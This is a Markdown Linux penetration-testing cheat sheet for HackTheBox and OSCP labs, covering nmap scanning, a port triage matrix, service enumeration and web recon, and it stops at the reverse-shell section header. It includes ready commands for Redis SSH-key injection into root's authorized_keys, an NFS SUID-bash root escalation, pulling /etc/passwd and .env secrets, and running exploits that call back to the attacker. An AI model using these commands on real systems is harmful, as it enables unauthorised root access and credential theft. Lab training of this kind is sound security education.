---
aliases:
  - Linux Master Playbook
  - Linux Oracle
  - HTB Linux Guide
tags:
  - htb
  - oscp
  - linux
  - methodology
  - runbook
  - cheatsheet
  - master
type: master-playbook
os: linux
version: 2.0
---
# 🐧 Linux Penetration Testing & HackTheBox, Operational Oracle

> [!abstract] 🗺️ Operational Index, Kill Chain Map (From IP to Root)
> | Phase | Section | Operational Purpose | Key Action & Target | Quick Link |
> | :---: | :--- | :--- | :--- | :---: |
> | **`0`** | **Initial Setup & Workspace** | Environment preparation | Variables `$IP`/`$TUN0`, `/etc/hosts`, `{scans, files, exploits}` folders | [[#0. Initial Setup & Workspace\|⚡ Setup]] |
> | **`1`** | **Network Recon & Nmap** | Port scanning | All-in-One TCP pipeline 65,535 + Deep Scan, Quick Scan, Top 20 UDP Scan | [[#1. Network Reconnaissance & Nmap Pipeline\|🔍 Recon]] |
> | **`2`** | **Service Triage (PentestPad)**| Port decision matrix | Triage of 28+ ports (FTP, SSH, NFS, Redis, MySQL, SNMP, LPD, Docker, etc.) | [[#2. Service Triage & Port Decision Matrix (PentestPad)\|🎯 Triage]] |
> | **`3`** | **Web Recon & Foothold** | Web reconnaissance & exploit | SSL SANs, Feroxbuster, FFUF vhost, .git, PCAP, SQLi, SSTI, CmdInj, CVE | [[#3. Web Recon, Content Discovery & Foothold\|🌐 Web]] |
> | **`4`** | **Shells, PTY & Persistence** | Reverse shell & stability | Base64-wrapped payload, 4-step PTY stabilization, SSH key injection | [[#4. Reverse Shells, PTY Stabilization & Persistence\|🐚 Shells]] |
> | **`5`** | **File Transfer** | Tool upload | HTTP `/dev/shm`, raw `/dev/tcp` socket, offline chunked Base64 | [[#5. File Transfer (Attacker ↔ Target)\|📦 Transfer]] |
> | **`6`** | **Lateral Movement** | From service user to target | Credential hunting, local DB dumps, loopback 127.0.0.1 ports, user switch | [[#6. Internal Reconnaissance & Lateral Movement\|👤 Lateral]] |
> | **`7`** | **Systematic PrivEsc** | Escalation to Root (7 Levels) | Sudo, Capabilities, SUID + GTFOBins, Groups, .pth, Incron, Node 9229, LinPEAS | [[#7. Systematic Tiered Privilege Escalation\|👑 PrivEsc]] |
> | **`8`** | **Pivoting & Tunneling** | Exposing internal services | Chisel reverse client/server, SOCKS5 proxy, SSH -L/-D/-R, Socat | [[#8. Pivoting & Port Forwarding\|🚇 Pivoting]] |
> | **`9`** | **Password Cracking** | Credential decryption | Hashcat (Shadow, DBs, best66), John (SSH keys, zip, pdf), PBKDF2 script | [[#9. Password Cracking & Post-Loot\|🔓 Cracking]] |
> | **`10`**| **Flags & Evidence** | Validation and reporting | Capture `user.txt`/`root.txt`, SHA256 hash check, evidence logging | [[#10. Flags & Report Evidence\|🚩 Flags]] |
---

## 🏷️ Variable Definitions & Shell Setup

Before starting any operation, export the environment variables in your terminal. Every command in this manual is designed to work immediately via copy-paste.

| Variable | Description | Example |
| :--- | :--- | :--- |
| **`$IP`** | Target IP address (auto-synced with `htb <IP>`) | `10.129.100.50` |
| **`$DOMAIN`** | Target's domain name or main vhost | `target.htb` |
| **`$TUN0`** | Your IP address on the HackTheBox / Academy VPN | `10.10.14.X` |
| **`$LPORT`** | Local port to listen on for the reverse shell | `4444` or `9001` |
| **`$PORT`** | Specific remote service port | `80`, `22`, `445`, `3306` |
| **`$USER`** | Username identified during enumeration | `admin`, `www-data` |
| **`$PASS`** | Identified password or credential | `Password123!` |

```bash
# 1. Set the target IP (or use the automatic command: htb <IP>)
export IP="10.129.X.X"

# 2. Target domain
export DOMAIN="target.htb"

# 3. Auto-detect VPN IP on tun0 interface
export TUN0=$(ip -4 addr show tun0 2>/dev/null | grep -oP '(?<=inet\s)\d+(\.\d+){3}')

# 4. Local listener port for reverse shell
export LPORT=4444
```

---

## 0. Initial Setup & Workspace

Create a clean working directory for the target machine with the minimal structure you need, and set up name resolution in `/etc/hosts`.

```bash
# 1. Create the standard folder structure (just scans, files, exploits)
#> Tidy workspace: scan output, files downloaded from the target, exploits to compile
#- mkdir -p : creates the folders (and intermediate ones) without erroring if they exist
#- {scans,files,exploits} : bash brace expansion — creates the three folders in one go
mkdir -p {scans,files,exploits}

# 2. Add the IP and domain to /etc/hosts
#> Essential for vhosts: many web apps only respond to the name, not the bare IP
#- echo "$IP $DOMAIN" : produces the host line to add
#- sudo tee -a /etc/hosts : appends (-a) the line to the system file with root privileges
echo "$IP $DOMAIN" | sudo tee -a /etc/hosts

# 3. Quick ICMP reachability test
#> Confirms the target is alive and reachable over the VPN before wasting time scanning
#- ping -c 2 : sends only 2 ICMP packets and exits (count 2)
ping -c 2 $IP
```

---

## 1. Network Reconnaissance & Nmap Pipeline

Run the scan sequence to map the whole attack surface without wasting time. All output is stored under `scans/`.

### 1.1 All-in-One TCP Pipeline (65,535-Port Discovery + Targeted Deep Scan)
Scans all 65,535 ports at maximum speed, precisely extracts the **open** ports, and immediately launches the targeted deep scan (`-sC -sV`):
```bash
#- command nmap : ignore any nmap alias and use the real binary
#- -p- : scan all 65,535 TCP ports (not just the top 1000)
#- --min-rate 5000 : send at least 5000 packets/sec (fast; tune to the network)
#- -Pn : skip host discovery, treat the host as up (useful if it ignores ping)
#- awk -F'/' '/open/' : extract only the port numbers marked 'open'
#- paste -sd, - : join the found ports into one comma-separated list
#- -sC : run the 'default' NSE script category (safe enumeration)
#- -sV : detect service name and version on each open port
#- -p$ports : targeted deep scan of only the open ports found in step 1
#- -oN scans/targeted.nmap : save the output in normal format to the given file
ports=$(command nmap -p- --min-rate 5000 -Pn $IP | awk -F'/' '/^[0-9].*open/{print $1}' | paste -sd, -) && [ -n "$ports" ] && nmap -sC -sV -p$ports -Pn -oN scans/targeted.nmap $IP
```

### 1.2 Quick TCP Scan (Top 1000 Ports)
Optional quick scan on the most common ports for an immediate first look:
```bash
#- -sC : run the default NSE scripts (safe, informative enumeration)
#- -sV : detect service name and version on each open port
#- -Pn : skip host discovery, treat the host as up
#- --min-rate 5000 : at least 5000 packets/sec to speed up the scan
#- -oN scans/initial.nmap : save the output in normal format to the given file
nmap -sC -sV -Pn --min-rate 5000 -oN scans/initial.nmap $IP
```

### 1.3 Targeted UDP Scan (Top 20 Critical Ports)
Fast, interactive UDP scan on key services (SNMP, DNS, TFTP, NTP):
```bash
#- sudo : the UDP scan (raw sockets) needs root privileges
#- -sU : run the UDP scan (services like DNS, SNMP, TFTP, NTP)
#- --top-ports 20 : limit to the 20 most common UDP ports (UDP scanning is slow)
#- -Pn : skip host discovery, treat the host as up
#- -oN scans/udp.nmap : save the output in normal format to the given file
sudo nmap -sU --top-ports 20 -Pn -oN scans/udp.nmap $IP
```

---

## 2. Service Triage & Port Decision Matrix (PentestPad)

> [!tip]- 🧭 Oracle Table, Full Linux Port & Service Matrix (Click to expand)
> | Port / Protocol | First Copy-Paste Command | Next Action / Immediate Check |
> | :--- | :--- | :--- |
> | **21 FTP** | `nmap --script ftp-anon,ftp-syst -p 21 $IP` | If anonymous → recursive download; if writable → test webshell upload in webroot |
> | **22 SSH** | `nc -vn $IP 22` · `ssh-audit $IP` | Banner grab, check weak algorithms, test discovered credentials |
> | **23 Telnet** | `telnet $IP 23` · `nc -vn $IP 23` | Cleartext traffic, default credentials (`admin:admin`, `root:root`) |
> | **25/587 SMTP** | `nc -vn $IP 25` → `VRFY root` | User enumeration via VRFY/EXPN, test open relay, check Postfix/Exim software |
> | **53 DNS** | `dig axfr @$IP $DOMAIN` | Zone Transfer → if positive, add the subdomains to `/etc/hosts` |
> | **69 UDP TFTP** | `tftp $IP -c get /etc/passwd` | Unauthenticated download of system files, configs or keys |
> | **80/443 Web** | `whatweb http://$IP` | Technology fingerprint, SSL SAN certs, vhost and directory fuzzing |
> | **88 Kerberos** | `kerbrute userenum -d $DOMAIN --dc $IP /usr/share/seclists/Usernames/top-usernames-shortlist.txt` | User enumeration without authentication |
> | **110 POP3 / 143 IMAP** | `nc -vn $IP 110` · `curl -k "imaps://$IP" -u $USER:$PASS` | Cleartext traffic sniffing, download email and extract credentials/attachments |
> | **111 RPC / 2049 NFS** | `showmount -e $IP` · `mount -t nfs -o nolock $IP:/share /mnt/nfs` | Search for sensitive files, backups, onboarding PDFs or `.ssh/` folders |
> | **139/445 Samba** | `netexec smb $IP -u '' -p '' --shares` · `smbclient -L //$IP -N` | Test null/guest session, recursive share download into `files/` |
> | **161 UDP SNMP** | `onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt $IP` | `snmpwalk -v2c -c <comm> $IP` → processes, interfaces, users and executed commands |
> | **389/636 LDAP** | `ldapsearch -x -H ldap://$IP -b "" -s base namingcontexts` | Dump the LDAP tree anonymously or with credentials |
> | **515 LPD Printer** | `nc -vn $IP 515` · Test RFC 1179 injection | Command injection via malformed print daemon parameters |
> | **873 rsync** | `rsync --list-only rsync://$IP/` | Unauthenticated file download/upload, write a key to `~/.ssh/authorized_keys` |
> | **1433 MSSQL** | `impacket-mssqlclient $USER:$PASS@$IP` | Schema queries, command execution via `xp_cmdshell`, linked servers |
> | **2375/2376 Docker** | `curl -s http://$IP:2375/version` · `docker -H tcp://$IP:2375 ps` | Unauthenticated exposed Docker daemon → instant escape by mounting the host's `/` |
> | **3306 MySQL** | `mysql -h $IP -u root --password=""` · `nxc mysql $IP -u '' -p ''` | Test passwordless root, dump databases, `information_schema` |
> | **4369 EPMD / 5672 Rabbit** | `erl -sname test -setcookie <COOKIE>` | Erlang port mapper → extract cluster cookie for RCE |
> | **5000 Docker Reg / Flask**| `curl -s http://$IP:5000/v2/_catalog` | Private Docker Registry catalog → download layers and inspect source files |
> | **5432 PostgreSQL** | `psql -h $IP -U postgres -W` | Dump tables, execute commands via `COPY ... FROM PROGRAM` |
> | **5985/5986 WinRM** | `evil-winrm -i $IP -u $USER -p $PASS` | Interactive remote shell with credentials or Pass-the-Hash |
> | **6379 Redis** | `redis-cli -h $IP ping` · `redis-cli -h $IP info` | Test no-auth → write an SSH key to `/root/.ssh/authorized_keys` or a cronjob |
> | **6443 K8s API** | `curl -sk https://$IP:6443/version` | Kubernetes/K3s API Server → test anonymous permissions or ServiceAccount token |
> | **8086 InfluxDB** | `curl -i -XPOST "http://$IP:8086/query" --data-urlencode "q=SHOW DATABASES"` | Unauthenticated REST API → dump measurements and credentials |
> | **10250 Kubelet** | `curl -sk https://$IP:10250/pods` | Kubelet API → dump pods or command execution if `--anonymous-auth` is enabled |
> | **9000 PHP-FPM / Portainer**| `cgi-fcgi -bind -connect $IP:9000` | FastCGI exploitation for arbitrary RCE on PHP |
> | **9200/9300 Elastic** | `curl -s http://$IP:9200/_cat/indices?v` · `curl -s http://$IP:9200/_search?q=*` | Dump indices, stored credentials and logs |
> | **9229 Node Inspector**| Chrome DevTools connection (`chrome://inspect`) | Remote Debugging protocol → run JS code as the process owner |
> | **11211 Memcached** | `echo "stats items" \| nc -vn $IP 11211` | Dump keys and sessions stored in RAM cache |
> | **27017 MongoDB** | `mongosh "mongodb://$IP:27017"` | No-auth connection → `show dbs`, `use <db>`, `db.<coll>.find()` |
> | **50000 Jenkins** | `http://$IP:50000/` or `http://$IP:8080/script` | Groovy Script Console → instant RCE |

---

### 2.1 Immediate Triage Commands for Key Services

```bash
# --- NFS (Port 2049 / 111) ---
# Show exported shares
#> First NFS check: list what is shared and under what path, before mounting anything
#- showmount : queries the NFS mountd service
#- -e : shows the host's list of exported shares ('export list')
showmount -e $IP

# Mount the share locally under /mnt/nfs
#> Mount the share as if it were a local folder: browse it looking for SSH keys, backups and sensitive files
#- mount -t nfs : mounts a filesystem of type NFS
#- -o nolock : disables file locking (avoids hangs when lockd is unreachable)
#- -o vers=3 : forces NFS version 3 (often without user authentication)
#- $IP:/share : remote host and path of the share to mount
#- /mnt/nfs : local mount point where you browse the files
sudo mkdir -p /mnt/nfs && sudo mount -t nfs -o nolock,vers=3 $IP:/share /mnt/nfs

# If /etc/exports has no_root_squash, mounting the share as root from Kali:
#> With no_root_squash your local root stays root on the share: create a SUID bash that gives you root on the target
# cp /bin/bash /mnt/nfs/rootbash && chmod +s /mnt/nfs/rootbash
# Then on the target run: /share/rootbash -p (to get a root shell)
```

```bash
# --- SMB / Samba (Port 445 / 139) ---
# List shares with anonymous login
#> First SMB test: find out which shares exist without any credentials
#- smbclient : SMB/CIFS client from the Samba suite
#- -L //$IP : lists the shares offered by the host
#- -N : no password (null/anonymous session attempt)
smbclient -L //$IP -N

# Anonymous interactive connection
#> Enter the share interactively to browse it manually file by file
#- //$IP/share : host and share name to connect to
#- -N : anonymous session without a password
smbclient //$IP/share -N

# Recursive download of every file in the share into files/
#> Download everything in bulk instead of browsing by hand: faster for later offline credential hunting
#- -N : anonymous session without a password
#- -c "..." : runs the given commands non-interactively
#- prompt OFF : turns off the per-file confirmation (non-interactive download)
#- recurse ON : descends recursively into every subfolder
#- mget * : downloads ('get') all matching files
smbclient //$IP/share -N -c "prompt OFF; recurse ON; mget *"
```

```bash
# --- SNMP (Port 161 UDP) ---
# Identify the valid community string
#> The community string is like an SNMP password: without it (often 'public') you can query nothing
#- onesixtyone : fast SNMP community-string brute-forcer
#- -c <file> : wordlist of community strings to try
#- $IP : target SNMP host
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt $IP

# Dump the list of running processes
#> Process arguments shown here often hide credentials passed in cleartext on the command line
#- snmpwalk : recursively walks a subtree of SNMP OIDs
#- -v2c : uses SNMP version 2c
#- -c public : community string (here 'public', the most common)
#- 1.3.6.1.2.1.25.4.2.1.2 : OID of the running-process table (HOST-RESOURCES-MIB)
snmpwalk -v2c -c public $IP 1.3.6.1.2.1.25.4.2.1.2

# Dump custom commands run via SNMP
#> Some daemons expose via SNMP the output of custom commands configured by the admin: worth checking
#- -v2c : uses SNMP version 2c
#- -c public : community string
#- 1.3.6.1.4.1.2021.50 : OID of custom 'extend' commands (UCD-SNMP-MIB)
snmpwalk -v2c -c public $IP 1.3.6.1.4.1.2021.50
```

```bash
# --- Redis (Port 6379) ---
# Quick connection test without credentials
#> Redis often has no authentication: a PONG here confirms full, immediate access to the service
#- redis-cli : Redis command-line client
#- -h $IP : Redis host to connect to
#- ping : test command; replies 'PONG' if the server is reachable and open
redis-cli -h $IP ping

# Information about the daemon version and database
#> The exact version is used to look up known CVEs specific to that Redis build
#- -h $IP : Redis host
#- info : prints the server's version, configuration and statistics
redis-cli -h $IP info

# List every stored key
#> Data stored in Redis (sessions, cache, config) can contain reusable credentials
#- -h $IP : Redis host
#- keys '*' : lists every key present ('*' pattern = anything)
redis-cli -h $IP keys '*'

# Write a public SSH key to unprotected Redis
#> Redis without auth can write arbitrary files: force-save a value as root's authorized_keys → direct SSH as root
#- -x set crackit : creates the 'crackit' key reading its value from stdin (-x)
#- config set dir /root/.ssh/ : moves the DB save folder to root's .ssh
#- config set dbfilename authorized_keys : renames the DB file to authorized_keys
#- save : flushes to disk, materializing your public key as authorized_keys
(echo -e "\n\n"; cat ~/.ssh/htb.pub; echo -e "\n\n") > /tmp/ssh.txt
redis-cli -h $IP -x set crackit < /tmp/ssh.txt
redis-cli -h $IP config set dir /root/.ssh/
redis-cli -h $IP config set dbfilename "authorized_keys"
redis-cli -h $IP save
```

```bash
# --- MySQL / MariaDB (Port 3306) ---
# Test passwordless root login
#> Many development installs leave root without a password: always the first thing to try
#- mysql : MySQL/MariaDB command-line client
#- -h $IP : database host
#- -u root : user to authenticate as
#- --password="" : empty password (tests the root account with no password)
#- -e "..." : runs the given query and exits (no interactive mode)
mysql -h $IP -u root --password="" -e "SHOW DATABASES;"

# Universal schema reconnaissance query for tables and columns
#> Maps every table/column of every application database in a single query: find at once where to look for credentials
#- -h $IP : database host
#- -u $USER : user
#- -p$PASS : password attached to the flag (no space, as mysql requires)
#- -e "SELECT ... information_schema.columns" : queries the catalog to list tables/columns
mysql -h $IP -u $USER -p$PASS -e "SELECT table_schema, table_name, column_name FROM information_schema.columns WHERE table_schema NOT IN ('information_schema','mysql','performance_schema','sys');"

# If the mysql client isn't installed on your box: Python3 one-liner with pymysql
#> pymysql is often already present (a common dependency of Python web apps): no need to apt install mysql-client
#- python3 -c "..." : runs the inline Python script
#- pymysql.connect(host,user,password) : opens the database connection
#- cur.execute / fetchall : runs the query and prints all resulting rows
python3 -c "import pymysql,sys; c=pymysql.connect(host='$IP',user='root',password=''); cur=c.cursor(); cur.execute('SHOW DATABASES;'); [print(r) for r in cur.fetchall()]"
```

```bash
# --- MySQL / MariaDB: Manual Enumeration (inside the mysql> prompt) ---
# 1. List every database visible to the connected user:
#> Always the first command: shows which databases exist and where to look
SHOW DATABASES;

# 2. Select the database of interest (e.g. the web app's own):
#> You move "into" the chosen database: from here queries target its tables
USE database_name;

# 3. List every table in the selected database:
#> Maps the tables present: look for names like users, accounts, credentials, config
SHOW TABLES;

# 4. Full dump of a specific table (e.g. users/credentials):
#> Dump every row: this is typically where you find password hashes, usernames, API keys
SELECT * FROM table_name;

# 5. Check the current user's privileges (FILE/SUPER can lead to RCE):
#> With FILE you can read/write files on the filesystem (e.g. a webshell in /var/www); SUPER opens up broader abuse
SHOW GRANTS FOR CURRENT_USER;
```

---

## 3. Web Recon, Content Discovery & Foothold

> [!important] 🌐 Full Web Exploitation Manual (Dedicated Oracle)
> The exhaustive, detailed guide to every web attack vector (**SQLi, Command Injection, SSTI, File Upload, LFI/RFI, SSRF, CSRF, XSS Bot Exploitation, XXE, Insecure Deserialization, JWT Bypasses, Prototype Pollution, GraphQL & MCP**) is centralized in the dedicated manual:
> 🔗 **🌐 Web Application Penetration Testing, Operational Oracle (section 11)**

The sequential flow for quick reconnaissance of the web service on the target:

### 3.1 Technology Fingerprinting & SSL Certificates
SSL certificates often reveal internal subdomains or virtual hosts (`staging.target.htb`, `mail.target.htb`):
```bash
# 1. Quick technology fingerprint
#> Identifies CMS, framework and versions in one shot: immediately steers the search for targeted exploits
#- whatweb : identifies a site's web technologies
#- -a 3 : aggression level 3 (deep scan, not just the homepage)
#- | tee scans/whatweb.txt : prints to screen AND saves the output to the file
whatweb -a 3 https://$DOMAIN | tee scans/whatweb.txt

# 2. HTTP headers and server banner
#> Headers often reveal the exact server/framework version, useful for looking up specific CVEs
#- curl : command-line HTTP client
#- -s : silent mode (no progress bar)
#- -I : fetch the HTTP headers only (HEAD method)
#- -k : accept invalid/self-signed TLS certificates
curl -sI -k https://$DOMAIN

# 3. Extract SAN (Subject Alternative Names) and CN from the SSL certificate
#> The certificate often lists internal vhosts/subdomains (staging, mail, api) not otherwise visible
#- openssl s_client -connect $IP:443 : opens a TLS connection to host:port
#- -servername $DOMAIN : sends the SNI (needed for vhost-based certificates)
#- openssl x509 -noout -text : decodes the certificate into readable form
#- grep -A 2 "Subject Alternative Name" : shows the SAN line and the 2 after it
openssl s_client -connect $IP:443 -servername $DOMAIN </dev/null 2>/dev/null | openssl x509 -noout -text | grep -A 2 "Subject Alternative Name"

# 4. Regex scraping for emails, subdomains and API endpoints from JS / HTML bundles
#> Client-side JS bundles often contain API endpoints and email addresses not linked anywhere else on the site
#- curl -s -k : silently downloads the bundle, ignoring the TLS certificate
#- grep -oP : prints only (-o) the matching parts using Perl regex (-P)
#- (?<=/api/) : lookbehind — captures what follows "/api/" without including it
#- sort -u : sorts and removes duplicates
curl -sk https://$DOMAIN/static/js/main.js | grep -oP '(?<=/api/)[a-zA-Z0-9_/.-]+' | sort -u
curl -sk https://$DOMAIN/ | grep -oP '(?<=\\@)[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}' | sort -u
```

### 3.2 Directory & File Busting (Feroxbuster & Gobuster)
```bash
# --- FEROXBUSTER (Primary Choice, Fast, Recursive, Auto-Redirect) ---
#> Recursively finds hidden folders and files; -x tries common extensions (.bak/.env often hide secrets)
#- -u http://$DOMAIN : base URL to start from
#- --redirects : follows HTTP redirects (30x) instead of stopping
#- -w <wordlist> : word list (candidate paths) to try
#- -x php,html,txt,json,js,bak,env : also try these extensions for each word
#- -k : ignore TLS certificate errors
#- -t 50 : 50 concurrent threads (speed)
#- --depth 2 : max recursion depth into found folders
#- -o scans/ferox_dirs.txt : save results to the file
feroxbuster -u http://$DOMAIN --redirects \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt \
  -x php,html,txt,json,js,bak,env -k -t 50 --depth 2 -o scans/ferox_dirs.txt

#- -u http://$DOMAIN:8443 : same as above but on another web port (8443)
#- -w api-endpoints.txt : wordlist specific to API endpoints
#- -x .../-k/-t/--depth/-o : same flags as the previous feroxbuster command
feroxbuster -u http://$DOMAIN:8443 --redirects \
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -x php,html,txt,json,js,bak,env -k -t 50 --depth 2 -o scans/ferox_dirs.txt

# --- GOBUSTER (Classic Alternative) ---
#> Same goal as feroxbuster: use it as a second opinion if a server blocks or throttles the other tool
#- dir : directory/file brute-forcing mode
#- -u http://$DOMAIN : base URL
#- -k : ignore TLS certificate errors
#- -r : follow HTTP redirects
#- -w <wordlist> : list of candidate paths
#- -x php,html,txt,json,js,bak,env : extensions to try for each word
#- -b 404 : treat status 404 as 'negative' (blacklist); show the others
#- -t 40 : 40 concurrent threads
#- -o scans/gobuster_dirs.txt : save results to the file
gobuster dir -u http://$DOMAIN -k -r \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt \
  -x php,html,txt,json,js,bak,env -b 404 -t 40 -o scans/gobuster_dirs.txt
```

### 3.3 Virtual Host & Subdomain Fuzzing (FFUF)
Essential on HackTheBox: a complex web application is almost always found on a hidden virtual host:
```bash
# 1. Quick VHost fuzzing (Top 5,000) with autocalibration (-ac)
#> On HTB the real app is often on a hidden vhost (dev./staging.): -ac filters out identical false-positive responses
#- ffuf : fast web fuzzer; FUZZ is the placeholder replaced by each word
#- -u http://$DOMAIN : target URL (the Host header changes, not the URL)
#- -H "Host: FUZZ.$DOMAIN" : injects the word into the Host header (vhost fuzzing)
#- -w <wordlist> : list of candidate subdomains
#- -k : ignore TLS certificate errors
#- -ac : autocalibration, auto-filters repeated 'noise' responses
#- -c : colored output
#- -o scans/vhosts.json : save the results as JSON
ffuf -u http://$DOMAIN -H "Host: FUZZ.$DOMAIN" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt \
  -k -ac -c -o scans/vhosts.json

# 2. View the results saved in the JSON file
#> Extracts just status and size from the JSON: spot at a glance the vhost whose response differs from default
#- jq : command-line JSON processor
#- -r : raw output (strings without quotes)
#- '.results[] | ...' : for each result print status, vhost name and size
jq -r '.results[] | "[\(.status)] \(.input.FUZZ).'$DOMAIN' (Size: \(.length))"' scans/vhosts.json 2>/dev/null

# 3. Deep VHost fuzzing (Top 20,000 / 110,000) if the quick one finds nothing
#> If the short wordlist finds nothing, widen the search before giving up
#- -u https://$DOMAIN : like the quick fuzzing but over HTTPS
#- -w subdomains-top1million-20000.txt : larger wordlist (20k subdomains)
#- -H/-k/-ac/-c/-o : same flags as the quick vhost fuzzing
ffuf -u https://$DOMAIN -H "Host: FUZZ.$DOMAIN" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  -k -ac -c -o scans/vhosts_deep.json

# 4. If you find a VHost (e.g. dev.target.htb), add it to /etc/hosts right away:
#> The vhost must be resolved locally before you can visit it in the browser or hit it with other tools
#- echo "$IP dev.$DOMAIN ..." : the 'IP names' line to add to /etc/hosts
#- | sudo tee -a /etc/hosts : appends (-a) to the system file via sudo
echo "$IP dev.$DOMAIN api.$DOMAIN staging.$DOMAIN" | sudo tee -a /etc/hosts
```

### 3.4 API Recon, Kiterunner & Automatic Documentation (Swagger / OpenAPI / GraphQL)

APIs often expose auto-generated definitions, documentation, or dedicated routing schemas:

* **Common documentation endpoints to check:**
  * `/swagger.json` or `/api/swagger.json`
  * `/openapi.json` or `/api/v1/openapi.json`
  * `/swagger-ui/` or `/swagger-ui.html`
  * `/api-docs` or `/v2/api-docs`
  * `/docs`
  * `/graphql` or `/graphiql`

```bash
# 1. Quick check for exposed OpenAPI / Swagger specs
#> If the API schema is exposed, you get the full endpoint map with no fuzzing at all
#- curl -s : silent mode (no progress bar)
#- -k : does not verify the TLS certificate (useful with self-signed certs)
#- jq -r '.paths | keys[]' : extracts, as raw text, the list of paths defined in the schema
#- 2>/dev/null : discards errors if the response is not valid JSON
curl -sk https://$DOMAIN/openapi.json | jq -r '.paths | keys[]' 2>/dev/null
curl -sk https://$DOMAIN/swagger.json | jq -r '.paths | keys[]' 2>/dev/null

# 2. Fuzz API documentation with SecLists
#> If the schema isn't at the standard URL, look for where the documentation is exposed
#- -u .../FUZZ : the word FUZZ is replaced by each wordlist entry
#- -w <file> : wordlist of API documentation paths
#- -mc 200,301,302 : shows only responses with these status codes (match codes)
ffuf -u https://$DOMAIN/FUZZ -w /usr/share/seclists/Discovery/Web-Content/swagger.txt -mc 200,301,302

# 3. KITERUNNER, quick API scan (routes-small.kite)
#> Kiterunner knows thousands of real API routes (not just words): finds endpoints a generic wordlist would miss
# NOTE: routes in the .kite file already include the /api/ prefix; point at the vhost root
#- kr scan <url> : scans the host using the compiled route dataset
#- -w ...routes-small.kite : compact API route dataset
#- --fail-status-codes 404 : treats 404s as "not found" (drops them from output)
#- -x 5 : 5 parallel requests per target (concurrency)
kr scan https://$DOMAIN -w ~/Tools/kiterunner/routes-small.kite --fail-status-codes 404 -x 5

# 4. KITERUNNER, forced deep scan (routes-large.kite)
#> If the small wordlist finds nothing, move to the extended dataset before giving up on the API
#- -w ...routes-large.kite : extended API route dataset
#- --kitebuilder-full-scan : tries every method/route combination in the dataset (slower but thorough)
#- --fail-status-codes 404 : drops 404s
#- -x 5 : 5 parallel requests
kr scan https://$DOMAIN -w ~/Tools/kiterunner/routes-large.kite --kitebuilder-full-scan --fail-status-codes 404 -x 5

# 5. KITERUNNER, bruteforce with a text wordlist (SecLists)
#> Variant with a classic text wordlist, when you prefer words over precompiled routes
#- kr brute <url> : bruteforces endpoints using a text wordlist
#- -w <file> : wordlist of API endpoints
#- -x 5 : 5 parallel requests
kr brute https://$DOMAIN/api -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt -x 5

# 6. Automatic endpoint & JS route crawling with Katana
#> Follows links and parses client-side JS (-jc) to find endpoints a simple crawler would miss
#- -u <url> : crawl starting URL
#- -jc : enables JavaScript parsing (JS crawling) to extract hidden endpoints
#- -d 3 : maximum crawl depth (3 link levels)
#- -o scans/katana_endpoints.txt : saves the found endpoints to a file
katana -u https://$DOMAIN -jc -d 3 -o scans/katana_endpoints.txt
```

### 3.5 Hunting Hidden Resources, Sensitive Files & Assets (.git, .env, PCAP)
```bash
# 1. Immediate check for sensitive files & configs
#> robots.txt often reveals paths the admin wanted hidden; .env/.git expose secrets and source code
#- curl -s : silent mode
#- -k : skips TLS certificate verification
curl -sk https://$DOMAIN/robots.txt               # Paths excluded from crawlers
curl -sk https://$DOMAIN/sitemap.xml              # Site map
curl -sk https://$DOMAIN/.env                     # Environment variables / secrets / API keys
curl -sk https://$DOMAIN/.git/HEAD                # Test exposure of the Git repository folder
curl -sk https://$DOMAIN/config.php.bak           # Backup config file

# 2. Dump an exposed .git repository (if .git/HEAD responds 200)
#> An exposed .git lets you rebuild the whole repository, including credentials removed in past commits
#- git-dumper <url/.git/> <dir> : downloads and rebuilds the exposed Git repository into the given folder
#- git log -p : shows the full commit history with diffs (patches) to hunt for removed secrets
git-dumper https://$DOMAIN/.git/ files/git_dump/
cd files/git_dump && git log -p

# 3. Analysis of downloaded PCAP files (search for cleartext HTTP / FTP / Telnet credentials)
#> Unencrypted protocols send credentials in cleartext over the wire: extract them straight from the pcap
#- tshark -r <file> : reads a saved capture file instead of capturing live
#- -Y "<filter>" : Wireshark display filter on the FTP USER/PASS commands
#- -T fields : prints only the selected fields instead of the detailed view
#- -e <field> : field to extract (here the FTP command and its argument)
tshark -r files/capture.pcap -Y "ftp.request.command == USER || ftp.request.command == PASS" -T fields -e ftp.request.command -e ftp.request.arg
```

### 3.6 Finding & Running Public CVE Exploits
```bash
# 1. Command-line search with searchsploit
#> Once you've identified the exact software version, immediately check for a ready public exploit
#- searchsploit "<term>" : searches the local Exploit-DB database for matching exploits
searchsploit "SoftwareName 1.2.3"
# Copy the exploit into the exploits/ folder
#> Copy the found PoC into your working folder instead of editing it inside searchsploit's shared repository
#- -m <id|file> : mirrors (copies) the given exploit into the current folder
searchsploit -m 12345.py exploits/

# 2. Set up an isolated Python virtual environment for modern PoCs
#> Modern PoCs require specific dependencies: isolate them in a venv so you don't break your system Python
#- python3 -m venv venv : creates a Python virtual environment in the venv folder
#- source venv/bin/activate : activates the environment (isolates pip and packages)
#- pip install -r requirements.txt : installs the PoC's dependencies (falls back to requests)
#- --target/--lhost/--lport : typical PoC arguments (target, your IP, listener port)
cd exploits/
python3 -m venv venv && source venv/bin/activate
pip install -r requirements.txt 2>/dev/null || pip install requests
python3 exploit.py --target http://$DOMAIN --lhost $TUN0 --lport $LPORT
```

> [!faq] ❓ Web Troubleshooting, What to Do When You're Stuck
> 1. **Getting 403 Forbidden everywhere?** Check headers like `X-Forwarded-For: 127.0.0.1`, `X-Custom-IP-Authorization: 127.0.0.1`, or internal proxy passes.
> 2. **Fuzzing finds nothing?** Switch wordlist (from `raft` to `directory-list-2.3-medium.txt`) and test unconventional extensions (`.action`, `.do`, `.json`, `.api`).
> 3. **Found a vhost but it points to the same page?** Look for `/api/`, `/admin/`, `/v1/` folders, a Swagger console, or GraphQL documentation (`/graphql`).
> 4. **Found credentials but no web login?** Try the credentials on SSH (port 22), FTP (port 21), SMB or exposed databases.
> 5. **Need depth on complex vectors?** Check the oracle: **🌐 Web Exploiting Master Playbook (section 11)**.

---

## 4. Reverse Shells, PTY Stabilization & Persistence

